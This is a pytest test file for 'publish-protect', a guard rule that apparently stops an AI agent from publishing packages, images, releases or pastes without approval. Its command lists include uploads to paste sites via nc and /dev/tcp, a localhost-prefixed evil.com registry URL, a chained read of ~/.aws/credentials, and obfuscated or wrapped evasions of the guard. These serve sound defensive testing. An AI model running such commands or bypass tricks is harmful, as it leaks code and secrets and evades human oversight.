"""publish-protect: commands that publish a package, image, release or paste."""
import json
import time

import pytest

from aegis import engine, publish, rules
from aegis.events import Event, HookEvent
from aegis.loader import load_policy
from aegis.policy import Action, Policy

P = Policy()
RULE = "publish-protect"


@pytest.fixture(autouse=True)
def _no_env(monkeypatch):
    for k in ("AEGIS_ALLOW_PUBLISH", "AEGIS_AGENT_NAME"):
        monkeypatch.delenv(k, raising=False)


def _ev(tool, cwd="/r/app", **args):
    return Event.make(HookEvent.PRE_TOOL_USE, tool=tool, args=args, cwd=cwd)


def _rule(ev, pol=P):
    return rules.rule_publish_protect(ev, pol)


def _sh(cmd, pol=P, cwd="/r/app"):
    return _rule(_ev("Bash", cwd=cwd, command=cmd), pol)


ASK = [
    # JavaScript
    "npm publish", "npm publish --access public", "npm --prefix pkg publish", "npm publ", "npm publish ./x.tgz --tag latest", "npm publish --dry-run=false",
    "npm publish --dry-run false", "npm publish --dry-run --no-dry-run", "npm dist-tag add x@1.0.0 latest", "npm deprecate x bad", "pnpm publish", "pnpm -r publish --no-git-checks",
    "pnpm --filter foo publish", "yarn publish", "yarn npm publish --access public", "yarn workspaces foreach -A npm publish", "yarn workspace foo npm publish", "bun publish",
    "deno publish", "npx jsr publish", "npx lerna publish from-package --yes", "npx @changesets/cli publish", "pnpm changeset publish", "npx semantic-release", "npx np", "npx -y release-it", "npx nx release", "nx release publish",
    # Python
    "twine upload dist/*", "python -m twine upload dist/*", "python3 -m build && twine upload -r pypi dist/*", "uv publish", "uv build && uv publish --token $T", "poetry publish --build",
    "flit publish", "hatch publish", "pdm publish", "maturin publish", "python setup.py sdist upload", "uvx twine upload dist/*", "poetry run twine upload dist/*", "pipx run twine upload dist/*",
    # other languages
    "cargo publish", "cargo publish -p core --allow-dirty", "cargo release patch --execute", "gem push x.gem", "bundle exec rake release", "mvn deploy", "mvn -B clean deploy -DskipTests", "./mvnw deploy", "mvn release:perform",
    "./gradlew publish", "./gradlew :lib:publishToSonatype closeAndReleaseSonatypeStagingRepository", "gradle publishPlugins", "gradle publishAllPublicationsToMavenRepository", "./gradlew jib", "sbt publishSigned", "sbt '; clean; publish'",
    "dotnet nuget push x.nupkg --source https://api.nuget.org/v3/index.json", "nuget push x.nupkg", "mix hex.publish", "dart pub publish --force", "pod trunk push x.podspec", "lein deploy clojars", "Publish-Module -Name x",
    # images and charts
    "docker push me/app:latest", "docker image push me/app", "podman push me/app docker://quay.io/me/app", "docker buildx build --push -t me/app .", "docker build --push -t me/app .", "docker buildx build -o type=registry -t me/app .",
    "docker buildx build --output type=image,name=me/app,push=true .", "docker compose push", "docker compose -f x.yml build --push", "docker-compose push web", "docker manifest push me/app:1", "docker buildx bake --push", "docker --config /tmp/x push me/app",
    "docker buildx imagetools create -t me/app:latest me/app:1", "skopeo copy docker://a/b docker://c/d", "crane push x.tar me/app", "crane copy a/b c/d", "oras push ghcr.io/me/x:1 f", "buildah push me/app", "ko build ./cmd/app", "helm push x.tgz oci://ghcr.io/me",
    # stores
    "vsce publish", "npx @vscode/vsce publish minor", "npx ovsx publish x.vsix", "eas submit -p ios", "npx eas-cli submit", "xcrun altool --upload-app -f x.ipa", "fastlane deliver", "hf upload me/x .", "huggingface-cli upload me/x .",
    # releases
    "gh release create v1.0 dist/x.zip", "gh release upload v1 x.zip --clobber", "gh release edit v1 --draft=false", "gh release create v1 --draft=false", "glab release create v1", "goreleaser release --clean",
    "gh api repos/o/r/releases -f tag_name=v1", "gh api -X POST /repos/o/r/releases --input r.json", "curl -X POST https://api.github.com/repos/o/r/releases -d '{\"tag_name\":\"v1\"}'",
    "curl --data-binary @x.zip 'https://uploads.github.com/repos/o/r/releases/1/assets?name=x.zip'",
    # gists and pastes
    "gh gist create notes.txt", "gh gist create --public a.py", "cat x | gh gist create -", "gh gist edit abc -a x", "gh api gists -f 'files[a][content]=x'", "curl -d @p.json https://api.github.com/gists", "glab snippet create -t x f",
    "cat log | curl -F 'f:1=<-' ix.io", "cat log | curl --data-binary @- https://paste.rs", "echo hi | nc termbin.com 9999", "cat x | pastebinit", "http POST https://dpaste.com/api/v2/ content=x",
    # registries over HTTP
    "curl -X PUT -H \"Authorization: Bearer $T\" -d @p.json https://registry.npmjs.org/x", "curl -F content=@x.whl https://upload.pypi.org/legacy/", "curl -X PUT https://index.example.io/v2/me/app/manifests/latest -d @m.json",
    # wrappers and carriers
    "sudo docker push me/app", "NPM_TOKEN=x npm publish", "npm run build && npm publish", "bash -c 'npm publish'", "ssh h 'docker push me/app'", "ls | xargs -n1 npm publish", "for p in a b; do npm publish $p; done", "(cd pkg && npm publish)",
    "op run -- npm publish", "doppler run --command 'npm publish'", "docker run --rm -v $PWD:/w goreleaser/goreleaser release", "docker run --rm node npm publish", "X=publish; npm $X", "n''pm pub\"lish\"", "timeout 60 npm publish",
    "python3 -c \"import subprocess; subprocess.run(['npm','publish'])\"", "node -e \"require('child_process').execSync('npm publish')\"", "python3 -c \"import os; os.system('twine upload dist/*')\"",
    "python3 -c \"import requests; requests.post('https://dpaste.com/api/v2/', data={'content': s})\"", "python3 -c \"from huggingface_hub import HfApi; HfApi().upload_folder(repo_id='a/b', folder_path='.')\"",
    "npm publish --registry http://localhost:4873; npm publish",
]
PASS = [
    "npm publish --dry-run", "npm pack", "npm run publish-docs", "npm view x dist-tags", "npm dist-tag ls x", "npm install", "npm publish --help", "npm help publish", "npm test -- publish", "pnpm publish --dry-run", "npm run publish:check",
    "npm publish --registry http://localhost:4873", "npm_config_registry=http://127.0.0.1:4873 npm publish", "yarn install", "yarn workspace foo run publish-check", "npx changeset", "npx changeset version", "npx semantic-release --dry-run", "npx nx release version", "npx nx release --dry-run", "npx lerna version",
    "twine check dist/*", "twine upload --repository-url http://localhost:8080 dist/*", "uv build", "uv publish --dry-run", "poetry build", "poetry publish --dry-run", "python setup.py sdist bdist_wheel", "python -m build", "python upload.py",
    "cargo publish --dry-run", "cargo publish -n", "cargo release patch", "cargo build --release", "cargo package", "gem build x.gemspec", "rake build", "mvn package", "mvn install", "mvn deploy -Dmaven.deploy.skip=true", "mvn -pl deploy package", "mvn -f deploy verify",
    "./gradlew build", "./gradlew publishToMavenLocal", "./gradlew jibDockerBuild", "./gradlew build -x publish", "gradle help --task publish", "sbt publishLocal", "sbt compile", "mix hex.info", "dart pub publish --dry-run", "dart pub get", "dotnet publish -c Release", "dotnet nuget push x.nupkg -s ./feed",
    "docker build -t me/app .", "docker pull me/app", "docker push localhost:5000/app", "docker tag a b", "docker buildx build --load -t x .", "docker buildx build --push -t localhost:5000/x .", "docker compose up -d", "docker compose build", "docker images push", "docker compose logs push",
    "skopeo inspect docker://a/b", "skopeo copy docker://a/b dir:/tmp/x", "crane ls a/b", "crane digest a/b", "ko build --local ./cmd/app", "KO_DOCKER_REPO=kind.local ko build ./x", "helm package .", "helm pull x", "podman push x oci:/tmp/x",
    "vsce package", "eas build -p ios", "fastlane test", "xcrun simctl list", "hf download me/x",
    "gh release list", "gh release view v1", "gh release download v1", "gh release create v1 --draft", "gh release edit v1 --notes x", "goreleaser build --snapshot", "goreleaser release --snapshot --clean", "goreleaser release --skip=publish", "goreleaser check",
    "gh api repos/o/r/releases", "gh api repos/o/r/releases/latest --jq .tag_name", "gh api gists", "gh gist list", "gh gist view x", "curl https://api.github.com/repos/o/r/releases", "gh pr create --title 'npm publish' --body x",
    "curl https://registry.npmjs.org/x", "curl -s https://pypi.org/pypi/x/json", "curl https://pastebin.com/raw/x", "curl -o x https://transfer.sh/a/x", "wget https://0x0.st/x", "nc -z termbin.com 9999", "curl -X PUT http://localhost:5000/v2/x/manifests/1 -d @m",
    "echo npm publish", "grep -rn 'npm publish' .", "git commit -m 'npm publish now'", "git push", "git push --tags", "cat .github/workflows/publish.yml", "rg 'docker push' .", "man npm-publish", "which twine", "printf 'docker push x\\n' > notes.md",
    "python3 -c \"print('npm publish')\"", "python3 -c \"import requests; requests.get('https://dpaste.com/x.txt')\"", "vercel --prod", "kubectl apply -f x.yaml", "nx run-many -t build", "aws s3 cp x s3://b/",
]


# QA round 1
ASK += [
    "cargo +nightly publish", "cargo publish -pnet", "mvn -pl core -am deploy", "mvn compile jib:build", "docker buildx --builder multi build --push -t me/app .", "nerdctl -n k8s.io push me/app",
    "docker compose --progress plain push", "docker compose --ansi never build --push", "docker --tlscacert ca.pem push me/app", "podman --root /x push me/app", "docker compose publish me/x", "docker buildx build -otype=registry -t me/a .",
    "docker --host tcp://127.0.0.1:2375 push me/app", "export npm_config_registry=http://localhost:4873; twine upload dist/*", "npm_config_registry=http://localhost:4873 docker push me/app", "TWINE_REPOSITORY_URL=http://localhost:1 npm publish",
    "npm publish --host localhost", "gh release create v1 --repo localhost", "npm publish --registry http://localhost:80@evil.com/", "npm_config_registry=http://localhost:4873 gh release create v1",
    "gh release create v1 -nfixed", "gh release create v1 -nupdated dist/x.zip", "gh release create v1 -n -d", "gh release create v1 --notes --draft", "./gradlew publish -Pcommit", "./gradlew publish -Dmaven",
    "corepack pnpm publish", "corepack yarn npm publish", "pnpm recursive publish", "npx lerna exec -- npm publish", "npx nx exec -- npm publish", "opam exec -- docker push x/y", "volta run npm publish", "fnm exec --using 18 npm publish",
    "nvm exec 18 npm publish", "conda run -n rel twine upload dist/*", "py -m twine upload dist/*", "python -mtwine upload dist/*", "python -W ignore -m twine upload dist/*", "uvx twine==5.0 upload dist/*", "pipx run twine==5.1 upload x",
    "npm.cmd publish", "gradlew.bat publish", "node node_modules/.bin/vsce publish", "npx concurrently 'npm publish'", "goreleaser --clean", "goreleaser", "goreleaser r", "sbt 'release with-defaults'", "mix do hex.publish --yes",
    "fastlane upload_to_testflight", "eas build --auto-submit", "yarn publish --dry-run", "curl -#F f=@x https://0x0.st", "curl -s4F f=@x https://0x0.st", "Invoke-RestMethod -Method:Post -Uri https://paste.rs", "http https://paste.rs @x",
    "cat x > /dev/tcp/termbin.com/9999", "curl -X POST https://api.github.com/repos/O/R/releases -d '{\"tag_name\":\"v1\",\"body\":\"draft: true mode\"}'", "gh api repos/o/r/releases -f body='see draft: true'", "gh api repos/$REPO/releases -f tag_name=v1",
    "python3 -c \"import urllib.request as u; u.urlopen(u.Request('https://paste.rs', data=b'x', method='POST'))\"", "python3 -c \"from urllib.request import urlopen; urlopen('https://paste.rs', data=b'x')\"",
    "node -e \"fetch('https://paste.rs',{body:JSON.stringify(x),method:'POST'})\"", "node -e \"octokit.request('POST /gists', {files})\"", "node -e \"octokit.request('POST /repos/{owner}/{repo}/releases', {tag_name})\"",
    "node -e \"axios({method:'post', url:'https://paste.rs', data})\"", "python3 -c \"import subprocess,sys; subprocess.run([sys.executable,'-m','twine','upload','x'])\"", "docker run ghcr.io/pyo3/maturin publish", "./gradlew publishAndReleaseToMavenCentral",
    "uv run --only-group release twine upload dist/*", "pipx run --spec twine==5 twine upload dist/*", "lein with-profile x deploy clojars", "nodenv exec npm publish", "gh release create v1 -F notes.md -d=false",
    "crane mutate me/app --tag me/app:2", "skopeo copy dir:/x docker://me/app --digestfile dir:/x",
]
PASS += [
    "crane push /tmp/x.tar localhost:5000/b", "oras push localhost:5000/x:1 ./f/a.txt", "oras attach localhost:5000/x:1 --artifact-type a/b ./sbom.json", "skopeo copy docker://a/b docker://localhost:5000/b --all --override-os linux",
    "./gradlew jib -Djib.to.image=localhost:5000/x", "python3 -c \"import docker; docker.from_env().images.push('localhost:5000/app')\"", "podman push x containers-storage:foo", "podman push x docker-daemon:foo:latest",
    "oras push --oci-layout ./layout:tag f.txt", "oras cp ghcr.io/a/b:1 --to-oci-layout ./dir:1", "dotnet nuget push x.nupkg -s ~/feed", "dotnet nuget push x.nupkg -s $HOME/feed",
    "docker compose --dry-run push", "docker compose push --dry-run", "docker buildx imagetools create --dry-run -t me/app:latest me/app:1", "docker buildx bake --print --push", "dart pub publish -n", "npx np --preview", "rake release -n", "rake -T release",
    "python setup.py sdist upload --dry-run", "mvn release:perform -DdryRun=true", "auto shipit -d", "gist -l", "gist -r abc", "pastebinit -l", "npx release-it --release-version", "npx release-it --changelog",
    "./gradlew tasks --group publishing", "./gradlew dependencies --configuration publish", "./gradlew dependencyInsight --dependency publish", "./gradlew publishTestResults", "./gradlew publishCoverageReport", "./gradlew publisherTest",
    "./gradlew publishAllPublicationsToBuildDirRepository", "./gradlew publishPlugins --validate-only", "sbt 'show publish / skip'", "sbt 'inspect publish'", "sbt 'set publish / skip := true' compile", "cargo release version patch --execute",
    "fastlane deliver init", "fastlane supply init", "goreleaser release --skip=validate --skip=publish", "goreleaser --version", "gh release edit v1 --draft=true --latest", "gh release create v1 -d -n x", "curl https://example.com --data-raw https://paste.rs/abc",
    "curl --proxy https://paste.rs -d x https://example.com", "gh api -X POST repos/o/r/contents/docs/releases -f a=b", "curl -X PUT https://app.example.com/v2/apps/x/manifests/prod -d @k8s.yaml",
    "npm -w publish test", "pnpm --filter publish build", "yarn workspace web add publish", "mise ls np", "asdf list gist", "python3 -c \"# model.push_to_hub('x')\"", "corepack enable", "conda install twine", "nvm use 18", "cargo publish --list",
]

# QA round 2
ASK += [
    "node -e \"fetch('https://paste.rs',{body:'fix #3',method:'POST'})\"", "python3 -c \"import requests; print('PR #1'); requests.post('https://paste.rs',data='x')\"", "python3 -c \"import requests; n=7 // 2; requests.post('https://paste.rs',data='x')\"",
    "node <<'E'\nfetch('https://api.github.com/gists', {\n  headers: {'Content-Type': 'text/plain; charset=utf-8'},\n  method: 'POST',\n  body: JSON.stringify({files:{}})\n})\nE",
    "python3 <<'E'\nimport urllib.request\nr = urllib.request.Request(\n    'https://registry.npmjs.org/x',\n    data=b,\n    method=\"PUT\")\nurllib.request.urlopen(r)\nE",
    "python3 -c \"from urllib.request import urlopen; urlopen('https://paste.rs', b'x')\"", "http --form https://0x0.st file@x", "http --json https://api.github.com/gists files:=@x", "xh --form https://0x0.st file@x", "http -b https://paste.rs body=x",
    "pnpm -w publish", "mvn deploy -DdryRun=true", "mvn -DdryRun clean deploy", "mvn release:perform -Dmaven.deploy.skip=true", "sbt '+ publish'", "sbt '++2.13.8 publishSigned'", "sbt 'all core/publish util/publish'",
    "conda run -n twine twine upload dist/*", "mamba run -n python twine upload dist/*", "npx --registry https://registry.npmjs.org semantic-release", "npx --yes --registry https://r lerna publish", "uvx 'twine[keyring]' upload dist/*", "uvx 'twine>=5' upload x",
    "fastlane supply --track init", "semantic-release --plugins changelog", "wgetpaste -l Bash x.sh", "./gradlew publishLocalizationPublicationToMavenCentralRepository", "./gradlew publishAllPublicationsToLocalizationRepoRepository",
    "docker buildx build --push -t localhost:5000/x -t myapp .", "npm publish --registry http://localhost:4873 --@me:registry=https://registry.npmjs.org", "python -Im twine upload x", "uvx --index-url https://i twine upload x",
    "gh release edit v1 --draft=False", "lein do clean, test, uberjar, deploy clojars", "npx lerna --loglevel info exec -- npm publish", "helm push x.tgz oci://ghcr.io/me --ca-file localhost",
    "npx lerna publish --registry https://r",
    # QA round 3
    "mvn nexus-staging:release -DdryRun", "./gradlew publishReportToolPublicationToMavenCentralRepository", "uvx --keyring-provider subprocess twine upload x", "nvm exec v18.1 npm publish",
    # QA round 4
    "micromamba run -a stdout -n rel twine upload x", "volta run --env A=b npm publish", "fnm exec --arch x64 --using 18 npm publish", "nvm exec current npm publish", "micromamba run -r /opt/mm -n rel twine upload x",
]
PASS += [
    "python3 - <<'E'\nimport json, urllib.request\nreq = urllib.request.Request(\"https://api.github.com/repos/cli/cli/releases\", headers={\"User-Agent\": \"x\"})\nprint(json.load(urllib.request.urlopen(req))[0])\nE",
    "python3 -c \"import urllib.request as u; u.urlopen('https://api.github.com/repos/o/r/releases?per_page=5', timeout=5)\"", "python3 -c \"u.urlopen('https://api.github.com/gists', context=ctx)\"", "python3 -c \"u.urlopen('https://pastebin.com/raw/x', None, 10)\"",
    "python3 -c \"u.Request('https://api.github.com/gists', None, {'a': 'b'})\"", "python3 -c \"u.Request('https://api.github.com/gists', data=None)\"", "node -e \"new Request('https://api.github.com/gists', opts)\"",
    "node -e \"fetch('https://api.github.com/gists'); fetch('https://x.io', {method:'POST'})\"", "semantic-release --noop version", "semantic-release version --noop", "./gradlew publishTestReportToSlack", "./gradlew publishCoverageToCodecov",
    "conda run -n np python x.py", "goreleaser --debug check", "docker run --entrypoint sh goreleaser/goreleaser -c ls", "lein with-profile deploy test", "gist --delete abc", "helm push x.tgz oci://localhost:5000 --ca-file ca.crt",
    "npx lerna publish --registry http://localhost:4873", "mvn release:perform -DdryRun", "conda run -n x pytest -k gist", "conda run -n x ruff check np", "nvm exec 18 eslint np",
]


@pytest.mark.parametrize("cmd", ASK)
def test_asks(cmd):
    d = _sh(cmd)
    assert d and d.action == Action.ASK and d.rule == RULE, cmd


@pytest.mark.parametrize("cmd", PASS)
def test_passes(cmd):
    assert _sh(cmd) is None, cmd


@pytest.mark.parametrize("tool,args,hit", [
    ("mcp__npm__publish_package", {}, True), ("mcp__npm__publish", {}, True), ("mcp__docker__push_image", {}, True), ("mcp__docker__image_push", {}, True),
    ("mcp__github__create_release", {"tag_name": "v1"}, True), ("mcp__github__create_gist", {}, True), ("mcp__github__createGist", {}, True), ("mcp__gitlab__create_snippet", {}, True),
    ("mcp__github__upload_release_asset", {}, True), ("mcp__x__npm_publish", {}, True), ("mcp__pastebin__create_paste", {}, True),
    ("mcp__github__create_release", {"draft": True}, False), ("mcp__github__list_releases", {}, False), ("mcp__github__get_latest_release", {}, False), ("mcp__github__create_release_branch", {}, False),
    ("mcp__editor__create_snippet", {}, False), ("mcp__kafka__publish_message", {}, False), ("mcp__mqtt__publish", {}, False), ("mcp__github__push_files", {}, False), ("mcp__npm__search_packages", {}, False),
    # QA round 1
    ("mcp__github__github_create_release", {}, True), ("mcp__github__github_create_gist", {}, True), ("mcp__gitlab__gitlab_create_release", {}, True), ("mcp__npm__npm_publish_package", {}, True), ("mcp__docker__docker_push_image", {}, True),
    ("mcp__github__create_or_update_release", {}, True), ("mcp__github__update_release", {"draft": False}, True), ("mcp__github__update_release", {"body": "x"}, False), ("mcp__docker__build_and_push_image", {}, True), ("mcp__docker__build_image", {"push": True}, True),
    ("mcp__docker__build_image", {}, False), ("mcp__gist__create", {}, True), ("mcp__pastebin__create", {}, True), ("mcp__huggingface__push_to_hub", {}, True), ("mcp__docker__docker", {"args": ["push", "me/app"]}, True), ("mcp__docker__docker", {"args": ["ps"]}, False),
    ("mcp__cloudinary__upload_image", {}, False), ("mcp__slack__upload_image", {}, False), ("mcp__sentry__create_release", {}, False), ("mcp__jira__create_release", {}, False), ("mcp__shopify__upload_product_image", {}, False), ("mcp__grafana__upload_chart", {}, False),
    ("mcp__shipping__release_package", {}, False), ("mcp__clipboard__create_paste", {}, False), ("mcp__docker__push_image", {"image": "localhost:5000/app"}, False), ("mcp__npm__publish_package", {"registry": "http://localhost:4873"}, False),
    ("mcp__github__create_release", {"draft": "True"}, False), ("mcp__github__push_to_branch", {}, False), ("mcp__container__push", {}, False),
    # QA round 2
    ("mcp__docker__push_image", {"image": "me/app", "name": "localhost"}, True), ("mcp__docker__push_image", {"image": "me/app", "tag": "localhost"}, True), ("mcp__github__create_release", {"name": "localhost"}, True),
    ("mcp__docker__push_image", {"draft": True}, True), ("mcp__github__create_gist", {"draft": True}, True), ("mcp__github__release_create", {}, True), ("mcp__vscode__publish_extension", {}, True), ("mcp__vsce__publish", {}, True),
    ("mcp__docker__image_push_to_registry", {}, True), ("mcp__docker__compose_push", {}, True), ("mcp__docker__docker", {"command": "push", "args": ["me/app"]}, True), ("mcp__event_hub__push", {}, False), ("mcp__schema-registry__push", {}, False),
    ("mcp__github__add_release_to_board", {}, False), ("mcp__github__create_draft_release", {}, False), ("mcp__npm__publish", {"args": ["--dry-run"]}, False),
    # QA round 3
    ("mcp__release-tools__publish_to_npm", {}, True), ("mcp__release-tools__publish_to_pypi", {}, True), ("mcp__x__upload_to_pypi", {}, True), ("mcp__aws__push_image_to_ecr", {}, True), ("mcp__x__push_to_docker_hub", {}, True),
    ("mcp__x__push_to_ghcr", {}, True), ("mcp__docker__tag_and_push_image", {}, True), ("mcp__github__upload_asset_to_release", {}, True), ("mcp__x__upload_to_huggingface", {}, True), ("mcp__x__publish_to_crates_io", {}, True), ("mcp__github__add_release_asset", {}, True),
    ("mcp__github__create_release_with_notes", {}, True), ("mcp__docker__docker", {"command": "push me/app"}, True), ("mcp__docker__push_image", {"registry": "localhost:5000", "image": "ghcr.io/me/app"}, True),
    ("mcp__docker__push_image", {"registry": "localhost:5000", "image": "me/app"}, False), ("mcp__slack__upload_image_to_channel", {}, False), ("mcp__s3__upload_file_to_bucket", {}, False), ("mcp__kafka__publish_to_topic", {}, False),
    ("mcp__hub__commit_and_push", {}, False), ("mcp__container_apps__save_and_push_config", {}, False),
])
def test_mcp_tools(tool, args, hit):
    assert bool(_rule(_ev(tool, **args))) is hit


def test_mcp_shell_tool():
    assert _rule(_ev("mcp__shell__run_command", command="npm publish"))


def test_shell_script_that_is_run(tmp_path):
    (tmp_path / "rel.sh").write_text("#!/bin/bash\nset -e\nnpm ci\nnpm publish\n")
    assert "rel.sh" in _sh("./rel.sh", cwd=str(tmp_path)).message
    assert _sh("cat rel.sh", cwd=str(tmp_path)) is None


def test_package_script_that_is_run(tmp_path):
    (tmp_path / "package.json").write_text(json.dumps({"scripts": {
        "release": "npm run build && changeset publish", "build": "tsc", "ship": "npm run release", "loop": "npm run loop", "prebuild2": "npm publish", "build2": "tsc",
        "postversion": "git push && npm publish", "pub": "npm publish", "deploy": "npm publish", "ci": "npm publish", "bad": 3}}))
    (tmp_path / "sub").mkdir()
    cwd = str(tmp_path)
    for cmd in ("npm run release", "npm run ship", "yarn release", "pnpm release", "pnpm run release", "bun run release", "npm run build2", "npm version patch", "npm run-script release", "cd sub && npm --prefix .. run release"):
        d = _sh(cmd, cwd=cwd)
        assert d and "package script" in d.message, cmd
    for cmd in ("npm run build", "npm run loop", "npm run pub -- --dry-run", "yarn build", "npm run missing", "npm run bad", "npm run", "npm install", "yarn"):
        assert _sh(cmd, cwd=cwd) is None, cmd
    for cmd in ("yarn -s release", "pnpm --silent release", "npm run --loglevel error release", "node --run release"):
        assert _sh(cmd, cwd=cwd), cmd
    for cmd in ("pnpm --filter foo release", "npm run release -w foo", "npm --workspace foo run release", "yarn workspace foo run release", "pnpm pack"):
        assert _sh(cmd, cwd=cwd) is None, cmd
    for cmd in ("pnpm -w run ship", "pnpm -w release", "yarn release -r minor", "yarn release -w", "pnpm release -r", "yarn deploy", "yarn ci", "bun deploy", "pnpm release --dir dist", "yarn release --cwd /tmp/x"):
        assert _sh(cmd, cwd=cwd), cmd
    (tmp_path / "go.sh").write_text("npm run ship\n")
    assert _sh("bash go.sh", cwd=cwd)
    (tmp_path / "package.json").write_text("[" * 50_000)
    assert _sh("npm run release", cwd=cwd) is None


def test_writing_about_it_passes():
    assert _rule(_ev("Write", file_path="/r/app/rel.sh", content="npm publish\n")) is None


def test_modes_and_escapes(monkeypatch):
    cmd = "npm publish"
    assert _sh(cmd, Policy(publish={"mode": "deny"})).action == Action.DENY
    assert _sh(cmd, Policy(publish={"mode": "off"})) is None
    assert _sh(cmd, Policy(publish={"mode": "monitor"})) is None
    assert _sh(cmd, Policy(publish={"allow": ["^npm publish$"]})) is None
    assert _sh(cmd + "; twine upload x", Policy(publish={"allow": ["^npm publish$"]}))
    assert _sh(cmd + " # aegis-allow") is None
    monkeypatch.setenv("AEGIS_ALLOW_PUBLISH", "1")
    assert _sh(cmd) is None


def test_spawned_agent_cannot_escape(monkeypatch):
    monkeypatch.setenv("AEGIS_AGENT_NAME", "worker")
    assert _sh("npm publish # aegis-allow")


def test_agent_cannot_set_the_escape():
    assert engine.evaluate(_ev("Bash", command="AEGIS_ALLOW_PUBLISH=1 npm publish"), P).action != Action.ALLOW


def test_engine_and_policy_file(tmp_path):
    assert engine.evaluate(_ev("Bash", command="npm publish"), P).rule == RULE
    assert engine.evaluate(_ev("Bash", command="npm publish; cat ~/.aws/credentials"), P).action == Action.DENY
    f = tmp_path / "p.yaml"
    f.write_text("publish:\n  mode: deny\n")
    assert engine.evaluate(_ev("Bash", command="npm publish"), load_policy(str(f))).action == Action.DENY


def test_long_and_dense_input_is_fast():
    for cmd in ("npm view x; " * 8000, "$(" * 3000 + "npm publish", "a | " * 20000 + "npm publish", "curl " + "-H 'a: b' " * 10000 + "https://x.io", "x" * 300_000 + " npm publish",
                "python3 -c \"" + "HfApi huggingface_hub " * 4000 + "\"", "gradle " + "publish" * 25000 + "ToMavenLoca", "gradle " + "a:" * 60000 + "x", "mvn " + "a." * 60000 + ":b", "npm " + "-a b " * 30000 + "publish",
                "curl " + "https://x/v2/" * 12000, "sbt '" + "publish/" * 20000 + "'", "docker buildx build " + "-t a/b " * 25000 + "--push", "curl " + "a@" * 80000,
                "curl -X PUT -d @x " + "https://a/v2/b/manifests/1 " * 7500, "node <<X\n" + "axios({url:'a'" * 13000 + "\nX", "node <<X\n" + "fetch('https://a'," * 11000 + "\nX", "node <<X\n" + "Request('https://a', " * 9000 + "\nX"):
        t = time.time()
        _sh(cmd)
        assert time.time() - t < 3, cmd[:40]
    assert _sh("x" * 300_000 + " npm publish")


def test_never_raises_on_odd_input():
    for cmd in ("npm", "npm run", "docker", "docker push", "docker compose", "crane", "crane append", "helm push", "skopeo sync", "ko", "gh api", "glab api", "mvn", "gradle", "nc", "curl -X", "python -m", "npx", "yarn workspace", "npm --prefix", ")", "$(npm publish"):
        publish.PublishEval(None).text(cmd, 0)
